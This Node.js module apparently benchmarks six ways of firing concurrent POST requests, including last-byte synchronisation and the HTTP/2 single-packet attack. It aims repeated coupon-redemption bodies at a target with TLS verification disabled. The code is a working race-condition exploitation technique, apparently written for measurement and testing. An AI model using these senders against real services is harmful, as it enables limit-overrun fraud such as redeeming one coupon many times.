// Six ways to fire N POSTs at one target, from what most tools do to the single-packet attack.
// Each returns { releaseSpanUs } = time the client spent issuing the final writes, and a promise
// of all responses [{status, before}] where before=true means the reply came before the release.
import tls from 'node:tls'; import http2 from 'node:http2'
const now = () => Number(process.hrtime.bigint()) / 1e3            // microseconds
const sleep = ms => new Promise(r => setTimeout(r, ms))
const body = Buffer.from('{"code":"WELCOME50"}')
const h1req = (host, path) => Buffer.concat([Buffer.from(
  `POST ${path} HTTP/1.1\r\nHost: ${host}\r\nContent-Type: application/json\r\nContent-Length: ${body.length}\r\n\r\n`), body])

// Minimal HTTP/1.1 over TLS: resolves each response's status, in order, on one socket.
function h1conn(host, port, servername) {
  return new Promise((ok, fail) => {
    const s = tls.connect({ host, port, servername, rejectUnauthorized: false, ALPNProtocols: ['http/1.1'] }, () => ok(s))
    s.setNoDelay(true); s.on('error', fail)
    s.on('close', () => { while (s.waiters.length) { globalThis.__closedEarly = (globalThis.__closedEarly || 0) + 1; s.waiters.shift()(-1) } })
    let buf = ''; s.waiters = []
    s.on('data', d => {
      buf += d.toString('latin1')
      for (;;) {
        const he = buf.indexOf('\r\n\r\n'); if (he < 0) return
        const len = +(/content-length: *(\d+)/i.exec(buf.slice(0, he)) || [0, 0])[1]
        const chunked = /transfer-encoding: *chunked/i.test(buf.slice(0, he))
        let end
        if (chunked) { const z = buf.indexOf('\r\n0\r\n\r\n', he); if (z < 0) return; end = z + 7 } else { end = he + 4 + len; if (buf.length < end) return }
        const status = +buf.slice(9, 12); buf = buf.slice(end)
        s.waiters.shift()?.(status)
      }
    })
  })
}
const h1send = (s, bytes) => new Promise(ok => { s.waiters.push(ok); if (bytes) s.write(bytes) })

export async function h1Cold(t, n) {            // a new connection per request, each sent once connected (race-the-web, k6/Gatling defaults)
  let first = Infinity, last = 0
  const res = await Promise.all(Array.from({ length: n }, async (_, i) => {
    const s = await h1conn(t.host, t.h1port, t.sni); const tt = now(); first = Math.min(first, tt); last = Math.max(last, tt)
    const st = await h1send(s, h1req(t.sni, t.path(i))); s.destroy(); return { status: st }
  }))
  return { releaseSpanUs: last - first, res }
}
export async function h1Six(t, n) {             // a browser on HTTP/1.1: 6 connections, the rest queue (Postboy today)
  const socks = await Promise.all(Array.from({ length: Math.min(6, n) }, () => h1conn(t.host, t.h1port, t.sni)))
  let next = 0; const res = []
  await Promise.all(socks.map(async s => { while (next < n) { const i = next++; res[i] = { status: await h1send(s, h1req(t.sni, t.path(i))) } } s.destroy() }))
  return { releaseSpanUs: NaN, res }
}
async function warmSockets(t, n) {              // open N connections and send one harmless request on each
  const socks = await Promise.all(Array.from({ length: n }, () => h1conn(t.host, t.h1port, t.sni)))
  await Promise.all(socks.map(s => h1send(s, h1req(t.sni, '/hello.php'))))
  return socks
}
export async function h1Warm(t, n) {            // connections opened and warmed first, then every full request written in one loop
  const socks = await warmSockets(t, n)
  const t0 = now(); const ps = socks.map((s, i) => h1send(s, h1req(t.sni, t.path(i)))); const span = now() - t0
  const res = (await Promise.all(ps)).map(status => ({ status })); socks.forEach(s => s.destroy())
  return { releaseSpanUs: span, res }
}
export async function h1LastByte(t, n) {        // last-byte sync: all but the final byte, wait, then every final byte (Turbo Intruder THREADED gate)
  const socks = await warmSockets(t, n); let released = false
  const ps = socks.map((s, i) => { const r = h1req(t.sni, t.path(i)); s.write(r.subarray(0, -1)); return h1send(s, null).then(status => ({ status, before: !released })) })
  socks.forEach((s, i) => { s.tail = h1req(t.sni, t.path(i)).subarray(-1) })
  await sleep(100)
  released = true; const t0 = now(); socks.forEach(s => s.write(s.tail)); const span = now() - t0
  const res = await Promise.all(ps); socks.forEach(s => s.destroy())
  return { releaseSpanUs: span, res }
}
async function h2session(t, nagle = false) {
  const s = http2.connect(`https://${t.host}:${t.h2port}`, { createConnection: () => {
    const sock = tls.connect({ host: t.host, port: t.h2port, servername: t.sni, rejectUnauthorized: false, ALPNProtocols: ['h2'] })
    sock.setNoDelay(!nagle); return sock } })
  await new Promise((ok, fail) => { s.once('remoteSettings', ok); s.once('error', fail) })
  await new Promise(ok => { const r = s.request({ ':path': '/hello.php' }); r.on('data', () => {}); r.on('end', ok); r.end() })  // warm-up
  return s
}
const h2headers = (t, i) => ({ ':method': 'POST', ':path': t.path(i), 'content-type': 'application/json', 'content-length': String(body.length) })
const h2wait = (r, flag) => new Promise(ok => { let status = 0; r.on('response', h => { status = h[':status'] }); r.on('data', () => {}); r.on('end', () => ok({ status, before: flag ? !flag.released : undefined })); r.on('error', () => ok({ status: -1 })) })
export async function h2Burst(t, n) {           // one HTTP/2 connection, N complete requests issued in one tick
  const s = await h2session(t)
  const t0 = now(); const ps = Array.from({ length: n }, (_, i) => { const r = s.request(h2headers(t, i)); r.end(body); return h2wait(r) }); const span = now() - t0
  const res = await Promise.all(ps); s.close(); return { releaseSpanUs: span, res }
}
export async function h2SinglePacket(t, n, { nagle = true } = {}) {   // single-packet attack (Kettle 2023)
  const s = await h2session(t, nagle); const flag = { released: false }
  const streams = Array.from({ length: n }, (_, i) => { const r = s.request(h2headers(t, i), { endStream: false }); r.write(body.subarray(0, -1)); return r })
  const ps = streams.map(r => h2wait(r, flag))
  await sleep(100)
  await new Promise(ok => s.ping(ok))           // a ping so the release is not the first packet after idle
  flag.released = true; const t0 = now(); streams.forEach(r => r.end(body.subarray(-1))); const span = now() - t0
  const res = await Promise.all(ps); s.close(); return { releaseSpanUs: span, res }
}
export const senders = { h1Cold, h1Six, h1Warm, h1LastByte, h2Burst, h2SinglePacket }
